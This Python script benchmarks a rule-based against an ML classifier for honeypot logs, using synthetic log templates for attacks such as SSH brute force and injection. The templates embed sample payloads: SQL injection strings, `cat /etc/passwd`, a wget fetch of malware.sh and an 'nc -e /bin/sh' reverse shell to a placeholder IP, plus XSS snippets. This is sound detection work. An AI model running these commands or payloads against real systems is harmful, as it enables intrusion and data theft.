import os
import time
import logging
import argparse
import random
import json
import numpy as np
import matplotlib.pyplot as plt
from datetime import datetime
from pathlib import Path

# Import both classifiers
import classifier as rule_based
from ml_baseline import MLBaselineClassifier

# Configure logging
logging.basicConfig(level=logging.INFO, 
                    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

# Constants
ATTACK_TYPES = [
    "SSH Brute Force",
    "SQL Injection Attempt",
    "Command Injection",
    "Cross-Site Scripting (XSS)",
    "Port Scanning",
    "Malware Upload"
]

# Path for outputs
OUTPUT_DIR = os.path.join(os.path.dirname(__file__), 'comparison_results')
Path(OUTPUT_DIR).mkdir(exist_ok=True)

# Sample log templates for each attack type
LOG_TEMPLATES = {
    "SSH Brute Force": [
        "May 10 12:34:56 server sshd[12345]: Failed password for invalid user {user} from {ip} port {port} ssh2",
        "May 10 12:34:56 server sshd[12345]: Failed password for root from {ip} port {port} ssh2",
        "May 10 12:34:56 server sshd[12345]: Invalid user {user} from {ip} port {port}",
        "May 10 12:34:56 server sshd[12345]: User {user} from {ip} not allowed because not listed in AllowUsers",
        "May 10 12:34:56 server sshd[12345]: Authentication failure for {user} from {ip}"
    ],
    "SQL Injection Attempt": [
        "May 10 12:34:56 server apache2[12345]: [client {ip}] GET /login.php?username=admin'--&password=anything",
        "May 10 12:34:56 server apache2[12345]: [client {ip}] POST /search.php with payload 'UNION SELECT username, password FROM users'",
        "May 10 12:34:56 server apache2[12345]: [client {ip}] SQL Error: You have an error in your SQL syntax",
        "May 10 12:34:56 server apache2[12345]: [client {ip}] Attempted SQL injection detected: '1=1--'",
        "May 10 12:34:56 server nginx[12345]: [error] 12345#0: *123 ModSecurity: Access denied with code 403 (phase 2). Pattern match \"SELECT.*FROM\" at ARGS:query."
    ],
    "Command Injection": [
        "May 10 12:34:56 server apache2[12345]: [client {ip}] Attempted command injection: /bin/sh",
        "May 10 12:34:56 server apache2[12345]: [client {ip}] Suspicious command detected: `cat /etc/passwd`",
        "May 10 12:34:56 server nginx[12345]: [error] 12345#0: *123 ModSecurity: Access denied with code 403 (phase 2). Pattern match \";ls -la\" at ARGS:command",
        "May 10 12:34:56 server apache2[12345]: [client {ip}] POST /process.php with payload '|wget http://{ip}/malware.sh'",
        "May 10 12:34:56 server apache2[12345]: [client {ip}] Attempt to execute: nc -e /bin/sh {ip} {port}"
    ],
    "Cross-Site Scripting (XSS)": [
        "May 10 12:34:56 server apache2[12345]: [client {ip}] XSS attempt detected: <script>alert('XSS')</script>",
        "May 10 12:34:56 server nginx[12345]: [error] 12345#0: *123 ModSecurity: Access denied with code 403 (phase 2). Pattern match \"<script>\" at ARGS:comment",
        "May 10 12:34:56 server apache2[12345]: [client {ip}] POST /comment.php with payload 'javascript:alert(document.cookie)'",
        "May 10 12:34:56 server apache2[12345]: [client {ip}] Potential XSS: <img src=x onerror=alert(1)>",
        "May 10 12:34:56 server nginx[12345]: [error] 12345#0: *123 ModSecurity: Access denied with code 403 (phase 2). Detected potential XSS using javascript eval()"
    ],
    "Port Scanning": [
        "May 10 12:34:56 server iptables: SCAN-detected: IN=eth0 OUT= MAC=00:11:22:33:44:55 SRC={ip} DST=10.0.0.1 PROTO=TCP SPT={src_port} DPT=22",
        "May 10 12:34:56 server iptables: SCAN-detected: IN=eth0 OUT= MAC=00:11:22:33:44:55 SRC={ip} DST=10.0.0.1 PROTO=TCP SPT={src_port} DPT=80",
        "May 10 12:34:56 server kernel: [12345.678] TCP: port scan detected from {ip}. Blocking for 3600 seconds",
        "May 10 12:34:56 server fail2ban: [ssh] Ban {ip} - Port scan detected",
        "May 10 12:34:56 server firewall: Multiple connection attempts from {ip}, possible nmap scan detected"
    ],
    "Malware Upload": [
        "May 10 12:34:56 server apache2[12345]: [client {ip}] File upload attempt detected: malware.exe",
        "May 10 12:34:56 server nginx[12345]: [error] 12345#0: *123 AV-Scanner: Malware detected in uploaded file 'ransomware.exe'",
        "May 10 12:34:56 server clamav[12345]: /tmp/upload/backdoor.sh: Trojan.Agent-12345 FOUND",
        "May 10 12:34:56 server apache2[12345]: [client {ip}] Malicious file upload blocked: webshell.php",
        "May 10 12:34:56 server security[12345]: Suspicious executable upload detected from {ip}"
    ]
}

def generate_sample_dataset(num_samples=100, test_size=0.3, seed=42):
    """
    Generate a sample dataset for training and testing classifiers
    
    Args:
        num_samples (int): Number of samples to generate
        test_size (float): Proportion of samples to use for testing
        seed (int): Random seed for reproducibility
        
    Returns:
        tuple: (train_logs, train_labels, test_logs, test_labels)
    """
    random.seed(seed)
    np.random.seed(seed)
    
    # Lists to store generated data
    all_logs = []
    all_labels = []
    
    # Generate logs for each attack type
    for attack_type in ATTACK_TYPES:
        # Determine number of samples for this attack type
        num_attack_samples = num_samples // len(ATTACK_TYPES)
        
        for _ in range(num_attack_samples):
            # Randomly select a template for this attack type
            template = random.choice(LOG_TEMPLATES[attack_type])
            
            # Fill in template variables
            log_entry = template.format(
                user=random.choice(['admin', 'root', 'user', 'guest', 'test']),
                ip=f"{random.randint(1, 255)}.{random.randint(1, 255)}.{random.randint(1, 255)}.{random.randint(1, 255)}",
                port=random.randint(1000, 65535),
                src_port=random.randint(1000, 65535)
            )
            
            # Add some noise/variation
            if random.random() < 0.2:  # 20% chance to add noise
                log_entry += f" {random.choice(['process_id', 'thread', 'session'])}: {random.randint(1000, 9999)}"
            
            # Add to the dataset
            all_logs.append(log_entry)
            all_labels.append(attack_type)
    
    # Shuffle the dataset
    combined = list(zip(all_logs, all_labels))
    random.shuffle(combined)
    all_logs, all_labels = zip(*combined)
    
    # Split into train and test sets
    split_idx = int(len(all_logs) * (1 - test_size))
    train_logs = all_logs[:split_idx]
    train_labels = all_labels[:split_idx]
    test_logs = all_logs[split_idx:]
    test_labels = all_labels[split_idx:]
    
    return train_logs, train_labels, test_logs, test_labels

def measure_classification_time(classifier_func, logs, repeat=3):
    """
    Measure the time taken to classify a set of logs
    
    Args:
        classifier_func: Classification function to test
        logs (list): List of log entries to classify
        repeat (int): Number of times to repeat measurement for reliability
        
    Returns:
        float: Average time per classification in milliseconds
    """
    times = []
    
    for _ in range(repeat):
        start_time = time.time()
        
        for log in logs:
            classifier_func(log)
        
        end_time = time.time()
        elapsed = (end_time - start_time) * 1000  # Convert to milliseconds
        times.append(elapsed / len(logs))  # Average time per log
    
    return sum(times) / len(times)

def compare_classifiers(ml_classifier, test_logs, test_labels):
    """
    Compare the rule-based and ML classifiers on accuracy and performance
    
    Args:
        ml_classifier: Trained ML classifier instance
        test_logs (list): List of log entries to test on
        test_labels (list): List of true labels for test logs
        
    Returns:
        dict: Comparison results
    """
    results = {}
    
    # Measure rule-based classifier performance
    rule_based_time = measure_classification_time(rule_based.classify_log, test_logs)
    
    # Measure ML classifier performance
    ml_time = measure_classification_time(ml_classifier.classify, test_logs)
    
    # Calculate accuracy for rule-based classifier
    rule_based_predictions = [rule_based.classify_log(log) for log in test_logs]
    rule_based_accuracy = sum(1 for true, pred in zip(test_labels, rule_based_predictions) 
                              if true == pred) / len(test_labels)
    
    # Calculate accuracy for ML classifier
    ml_predictions = [ml_classifier.classify(log) for log in test_logs]
    ml_accuracy = sum(1 for true, pred in zip(test_labels, ml_predictions) 
                      if true == pred) / len(test_labels)
    
    # Calculate confusion matrices
    def create_confusion_matrix(y_true, y_pred, classes):
        matrix = {}
        for cls in classes:
            matrix[cls] = {'true_positive': 0, 'false_positive': 0, 
                           'false_negative': 0, 'true_negative': 0}
        
        for true, pred in zip(y_true, y_pred):
            for cls in classes:
                if true == cls and pred == cls:
                    matrix[cls]['true_positive'] += 1
                elif true != cls and pred != cls:
                    matrix[cls]['true_negative'] += 1
                elif true != cls and pred == cls:
                    matrix[cls]['false_positive'] += 1
                elif true == cls and pred != cls:
                    matrix[cls]['false_negative'] += 1
        
        return matrix
    
    rule_cm = create_confusion_matrix(test_labels, rule_based_predictions, ATTACK_TYPES)
    ml_cm = create_confusion_matrix(test_labels, ml_predictions, ATTACK_TYPES)
    
    # Calculate false positives overall
    rule_false_positives = sum(cls_stats['false_positive'] for cls_stats in rule_cm.values())
    ml_false_positives = sum(cls_stats['false_positive'] for cls_stats in ml_cm.values())
    
    # Store results
    results = {
        'rule_based': {
            'accuracy': rule_based_accuracy,
            'time_per_log_ms': rule_based_time,
            'false_positives': rule_false_positives,
            'confusion_matrix': rule_cm
        },
        'ml_baseline': {
            'accuracy': ml_accuracy,
            'time_per_log_ms': ml_time,
            'false_positives': ml_false_positives,
            'confusion_matrix': ml_cm
        }
    }
    
    return results

def create_comparison_chart(results, output_path):
    """
    Create a comparison chart between the rule-based and ML classifiers
    
    Args:
        results (dict): Comparison results
        output_path (str): Path to save the chart image
        
    Returns:
        str: Path to the saved chart
    """
    # Create figure with subplots
    fig, (ax1, ax2, ax3) = plt.subplots(1, 3, figsize=(15, 5))
    
    # Set style
    plt.style.use('ggplot')
    
    # Data for plotting
    classifiers = ['Rule-Based', 'ML Baseline']
    accuracies = [results['rule_based']['accuracy'], results['ml_baseline']['accuracy']]
    times = [results['rule_based']['time_per_log_ms'], results['ml_baseline']['time_per_log_ms']]
    fps = [results['rule_based']['false_positives'], results['ml_baseline']['false_positives']]
    
    # Colors
    colors = ['#1976D2', '#388E3C']
    
    # Plot accuracy
    ax1.bar(classifiers, accuracies, color=colors)
    ax1.set_title('Classification Accuracy')
    ax1.set_ylabel('Accuracy (%)')
    ax1.set_ylim([0, 1])
    ax1.set_yticks(np.arange(0, 1.1, 0.1))
    ax1.set_yticklabels([f'{int(x*100)}%' for x in np.arange(0, 1.1, 0.1)])
    
    # Add text labels
    for i, v in enumerate(accuracies):
        ax1.text(i, v + 0.02, f'{v:.1%}', ha='center')
    
    # Plot time per log
    ax2.bar(classifiers, times, color=colors)
    ax2.set_title('Time per Log')
    ax2.set_ylabel('Time (ms)')
    
    # Add text labels
    for i, v in enumerate(times):
        ax2.text(i, v + max(times)*0.05, f'{v:.2f} ms', ha='center')
    
    # Plot false positives
    ax3.bar(classifiers, fps, color=colors)
    ax3.set_title('False Positives')
    ax3.set_ylabel('Count')
    
    # Add text labels
    for i, v in enumerate(fps):
        ax3.text(i, v + 0.5, str(v), ha='center')
    
    # Adjust layout
    plt.tight_layout()
    
    # Save the chart
    plt.savefig(output_path, dpi=300, bbox_inches='tight')
    plt.close()
    
    return output_path

def generate_report(results, chart_path, output_path):
    """
    Generate a detailed report with the comparison results
    
    Args:
        results (dict): Comparison results
        chart_path (str): Path to the comparison chart
        output_path (str): Path to save the report
        
    Returns:
        str: Path to the saved report
    """
    with open(output_path, 'w') as f:
        f.write("# Classifier Comparison Report\n\n")
        f.write(f"Generated on: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n")
        
        f.write("## Summary\n\n")
        f.write(f"* Rule-Based Classifier Accuracy: {results['rule_based']['accuracy']:.2%}\n")
        f.write(f"* ML Baseline Classifier Accuracy: {results['ml_baseline']['accuracy']:.2%}\n\n")
        
        f.write(f"* Rule-Based Classification Time: {results['rule_based']['time_per_log_ms']:.2f} ms per log\n")
        f.write(f"* ML Baseline Classification Time: {results['ml_baseline']['time_per_log_ms']:.2f} ms per log\n\n")
        
        f.write(f"* Rule-Based False Positives: {results['rule_based']['false_positives']}\n")
        f.write(f"* ML Baseline False Positives: {results['ml_baseline']['false_positives']}\n\n")
        
        # Comparison metrics
        accuracy_diff = results['ml_baseline']['accuracy'] - results['rule_based']['accuracy']
        time_ratio = results['ml_baseline']['time_per_log_ms'] / results['rule_based']['time_per_log_ms']
        
        f.write("## Comparative Analysis\n\n")
        
        if accuracy_diff > 0:
            f.write(f"* ML Baseline is {accuracy_diff:.2%} more accurate than Rule-Based classifier\n")
        elif accuracy_diff < 0:
            f.write(f"* Rule-Based classifier is {abs(accuracy_diff):.2%} more accurate than ML Baseline\n")
        else:
            f.write("* Both classifiers have equal accuracy\n")
        
        if time_ratio > 1:
            f.write(f"* ML Baseline is {time_ratio:.2f}x slower than Rule-Based classifier\n")
        elif time_ratio < 1:
            f.write(f"* ML Baseline is {1/time_ratio:.2f}x faster than Rule-Based classifier\n")
        else:
            f.write("* Both classifiers have equal performance\n")
        
        f.write("\n## Detailed Results\n\n")
        
        # Save chart reference
        f.write(f"![Comparison Chart]({os.path.basename(chart_path)})\n\n")
        
        # Per-class performance
        f.write("### Per-Attack Type Performance\n\n")
        
        # Create a markdown table
        f.write("| Attack Type | Rule-Based Accuracy | ML Baseline Accuracy |\n")
        f.write("|------------|---------------------|---------------------|\n")
        
        for attack_type in ATTACK_TYPES:
            # Calculate per-class accuracy for rule-based
            rb_tp = results['rule_based']['confusion_matrix'][attack_type]['true_positive']
            rb_fn = results['rule_based']['confusion_matrix'][attack_type]['false_negative']
            rb_total = rb_tp + rb_fn
            rb_accuracy = rb_tp / rb_total if rb_total > 0 else 0
            
            # Calculate per-class accuracy for ML
            ml_tp = results['ml_baseline']['confusion_matrix'][attack_type]['true_positive']
            ml_fn = results['ml_baseline']['confusion_matrix'][attack_type]['false_negative']
            ml_total = ml_tp + ml_fn
            ml_accuracy = ml_tp / ml_total if ml_total > 0 else 0
            
            f.write(f"| {attack_type} | {rb_accuracy:.2%} | {ml_accuracy:.2%} |\n")
        
        f.write("\n## Conclusion\n\n")
        
        # Add conclusion
        if results['rule_based']['accuracy'] > results['ml_baseline']['accuracy']:
            f.write("The rule-based classifier currently outperforms the ML baseline in terms of accuracy. ")
        elif results['ml_baseline']['accuracy'] > results['rule_based']['accuracy']:
            f.write("The ML baseline classifier currently outperforms the rule-based classifier in terms of accuracy. ")
        else:
            f.write("Both classifiers perform equally well in terms of accuracy. ")
        
        if results['rule_based']['time_per_log_ms'] < results['ml_baseline']['time_per_log_ms']:
            f.write("However, the rule-based classifier is faster, which may be beneficial for real-time classification.\n\n")
        elif results['ml_baseline']['time_per_log_ms'] < results['rule_based']['time_per_log_ms']:
            f.write("Additionally, the ML baseline classifier is faster, which is beneficial for real-time classification.\n\n")
        else:
            f.write("Both have similar performance in terms of processing speed.\n\n")
        
        f.write("### Recommendations\n\n")
        
        f.write("* " + ("Consider using the ML classifier for improved accuracy" 
                       if results['ml_baseline']['accuracy'] > results['rule_based']['accuracy'] 
                       else "Stick with the rule-based classifier for better accuracy"))
        f.write(" and " + ("faster processing." 
                          if results['ml_baseline']['time_per_log_ms'] < results['rule_based']['time_per_log_ms'] 
                          else "more efficient processing.") + "\n")
        
        f.write("* Consider a hybrid approach where the ML model helps identify new attack patterns that can be formalized as rules.\n")
        f.write("* The ML model could be improved with more training data and feature engineering.\n")
    
    return output_path

def run_comparison(num_samples=100, test_size=0.3, seed=42):
    """
    Run a full comparison between the rule-based and ML classifiers
    
    Args:
        num_samples (int): Number of samples to generate
        test_size (float): Proportion of samples to use for testing
        seed (int): Random seed for reproducibility
        
    Returns:
        tuple: (results_dict, report_path, chart_path)
    """
    # Generate a dataset
    logger.info(f"Generating dataset with {num_samples} samples")
    train_logs, train_labels, test_logs, test_labels = generate_sample_dataset(
        num_samples=num_samples, test_size=test_size, seed=seed
    )
    
    logger.info(f"Training data: {len(train_logs)} samples")
    logger.info(f"Testing data: {len(test_logs)} samples")
    
    # Initialize the ML classifier
    logger.info("Initializing ML classifier")
    ml_classifier = MLBaselineClassifier()
    
    # Train the ML classifier
    logger.info("Training ML classifier")
    ml_classifier.train(train_logs, train_labels)
    
    # Compare the classifiers
    logger.info("Comparing classifiers")
    results = compare_classifiers(ml_classifier, test_logs, test_labels)
    
    # Save results as JSON
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_path = os.path.join(OUTPUT_DIR, f"comparison_results_{timestamp}.json")
    with open(results_path, 'w') as f:
        json.dump(results, f, indent=2)
    
    # Create comparison chart
    logger.info("Creating comparison chart")
    chart_path = os.path.join(OUTPUT_DIR, f"comparison_chart_{timestamp}.png")
    create_comparison_chart(results, chart_path)
    
    # Generate report
    logger.info("Generating comparison report")
    report_path = os.path.join(OUTPUT_DIR, f"evaluation_report_{timestamp}.md")
    generate_report(results, chart_path, report_path)
    
    logger.info(f"Comparison complete. Results saved to {OUTPUT_DIR}")
    logger.info(f"Report: {report_path}")
    logger.info(f"Chart: {chart_path}")
    
    return results, report_path, chart_path

def main():
    """Main entry point for the script"""
    parser = argparse.ArgumentParser(description="Compare rule-based and ML classifiers for honeypot logs")
    parser.add_argument("--samples", type=int, default=100, help="Number of samples to generate")
    parser.add_argument("--test-size", type=float, default=0.3, help="Proportion of samples to use for testing")
    parser.add_argument("--seed", type=int, default=42, help="Random seed for reproducibility")
    args = parser.parse_args()
    
    # Run the comparison
    _, report_path, chart_path = run_comparison(
        num_samples=args.samples,
        test_size=args.test_size,
        seed=args.seed
    )
    
    print(f"\nComparison complete!\n")
    print(f"Report saved to: {report_path}")
    print(f"Chart saved to: {chart_path}")
    print("\nView the report for detailed results.\n")

if __name__ == "__main__":
    main()